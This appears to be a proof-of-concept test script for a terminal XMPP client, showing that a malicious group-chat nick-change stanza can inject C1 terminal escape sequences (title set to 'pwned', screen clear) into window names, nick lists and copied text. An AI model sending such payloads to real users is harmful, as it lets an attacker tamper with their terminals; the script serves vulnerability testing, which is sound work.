import sys, types
# insert cwd here
# sys.path.insert(0, "INSERT_CWD_HERE")
import xmppc
from slixmpp import JID, ClientXMPP
from slixmpp.xmlstream import ET
from slixmpp.stanza import Presence, Message

xm = ClientXMPP("me@example.org/r", "x")
xm.register_plugin("xep_0045")
args = xmppc.parse_args(["me@example.org"])
app = xmppc.App(args, JID("me@example.org"), "x")
app.xmpp = xm
app.schedule_redraw = lambda: None

room = xmppc.Window("room", "room@conference.evil.org", "room@conference.evil.org")
room.joined = True; room.my_nick = "me"
app.windows.append(room)

def pres(xml):
    p = Presence(xm, ET.fromstring(xml)); return p

ESC = "&#x9d;"; BEL = "&#x9c;"   # C1 OSC ... ST
payload = f"x{ESC}]0;pwned{BEL}&#x9b;2J"
# 1) occupant 'bob' opens a PM window
app.on_message(Message(xm, ET.fromstring(
  "<message xmlns='jabber:client' type='chat' from='room@conference.evil.org/bob' to='me@example.org/r'><body>hi</body></message>")))
# 2) room says bob changed nick (303) to a nick full of escape codes
app.on_muc_presence(pres(
  "<presence xmlns='jabber:client' type='unavailable' from='room@conference.evil.org/bob'>"
  "<x xmlns='http://jabber.org/protocol/muc#user'>"
  f"<item affiliation='none' role='participant' nick='{payload}'/><status code='303'/></x></presence>"))
pm = app.find_window("room@conference.evil.org/" + payload.replace(ESC, "\x9d").replace(BEL, "\x9c").replace("&#x9b;", "\x9b"))
print("PM window name :", repr(pm and pm.name))
print("occupant nicks :", [repr(n) for n in room.occupants])
# 3) self rename with item_nick → own lines carry raw nick
app.on_muc_presence(pres(
  "<presence xmlns='jabber:client' type='unavailable' from='room@conference.evil.org/me'>"
  "<x xmlns='http://jabber.org/protocol/muc#user'>"
  f"<item affiliation='none' role='participant' nick='{payload}'/><status code='303'/><status code='110'/></x></presence>"))
print("my_nick        :", repr(room.my_nick))
# what copy mode would write for the PM window
app.copy_win = pm
lines, _ = app.plain_lines(pm)
print("copy header has ESC:", "\x9d" in pm.name)
print("copy lines w/ ESC  :", [l for l in lines if "\x9d" in l])
